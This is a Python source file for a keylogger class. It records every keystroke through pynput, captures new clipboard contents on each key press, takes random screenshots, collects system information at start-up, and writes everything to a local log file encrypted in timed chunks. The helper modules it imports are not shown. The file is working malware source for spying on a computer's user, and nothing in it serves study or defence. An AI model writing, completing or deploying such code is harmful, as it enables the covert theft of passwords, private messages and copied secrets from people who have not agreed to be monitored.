from pynput.keyboard import Key, Listener
import time
import threading
import json
import pyperclip
from encryption_manager import EncryptionManager
from system_recon import get_system_info
from screenshot_manager import ScreenshotManager
from datetime import datetime

class Keylogger:
    def __init__(self, interval=10, log_file="encrypted_logs.txt"):
        self.interval = interval  # Flush interval in seconds
        self.log_file = log_file
        self.log_buffer = ""
        self.encryptor = EncryptionManager()
        self.screenshot_mgr = ScreenshotManager()
        self.running = False
        self.timer = None
        self.last_clipboard = ""

    def check_clipboard(self):
        """Checks for new clipboard content."""
        try:
            current_clipboard = pyperclip.paste()
            if current_clipboard != self.last_clipboard:
                self.last_clipboard = current_clipboard
                timestamp = datetime.now().strftime("%H:%M:%S")
                return f"\n[CLIPBOARD @ {timestamp}] {current_clipboard}\n"
        except:
            pass
        return ""

    def append_to_log(self, string):
        """Adds keystroke to local buffer."""
        self.log_buffer += string

    def on_press(self, key):
        """Callback for key press event."""
        # Check clipboard on every key press (simple polling)
        clipboard_data = self.check_clipboard()
        if clipboard_data:
             self.append_to_log(clipboard_data)

        try:
            current_key = str(key.char)
        except AttributeError:
            if key == Key.space:
                current_key = " "
            elif key == Key.enter:
                current_key = " [ENTER]\n"
            elif key == Key.backspace:
                current_key = " [BACKSPACE] "
            else:
                current_key = f" [{str(key).replace('Key.', '')}] "
        
        self.append_to_log(current_key)

    def flush_logs(self):
        """Encrypts buffer and writes to file."""
        # Randomly take a screenshot (10% chance per flush to avoid spam)
        import random
        if random.random() < 0.1:
            self.screenshot_mgr.take_screenshot()

        if self.log_buffer:
            timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
            raw_data = f"\n\n--- LOG FLUSH: {timestamp} ---\n{self.log_buffer}"
            
            # Encrypt
            encrypted_data = self.encryptor.encrypt_data(raw_data)
            
            # Write (Append mode)
            with open(self.log_file, "ab") as f:
                f.write(encrypted_data + b"\n") # Newline delimiter for chunks
            
            print(f"[+] Flushed {len(self.log_buffer)} chars to {self.log_file} (Encrypted)")
            self.log_buffer = "" # Clear buffer
        
        if self.running:
            self.timer = threading.Timer(self.interval, self.flush_logs)
            self.timer.start()

    def start(self):
        """Starts the keylogger."""
        self.running = True
        
        # Reconnaissance Phase
        print("[*] Gathering System Info...")
        sys_info = get_system_info()
        header = f"--- NEW SESSION: {datetime.now()} ---\nSYSTEM INFO: {json.dumps(sys_info, indent=2)}\n\n"
        
        # Write Header
        with open(self.log_file, "ab") as f:
             f.write(self.encryptor.encrypt_data(header) + b"\n")

        # Start Timer
        self.timer = threading.Timer(self.interval, self.flush_logs)
        self.timer.start()

        # Start Listener
        print("[*] Keylogger Started. Press CTRL+C to stop.")
        self.listener = Listener(on_press=self.on_press)
        self.listener.start()
        
        # Keep main thread alive but responsive
        try:
            while self.running:
                time.sleep(0.5)
        except KeyboardInterrupt:
            self.stop()
            
    def stop(self):
        print("\n[*] Stopping Keylogger...")
        self.running = False
        if self.timer:
            self.timer.cancel()
        if hasattr(self, 'listener'):
            self.listener.stop()
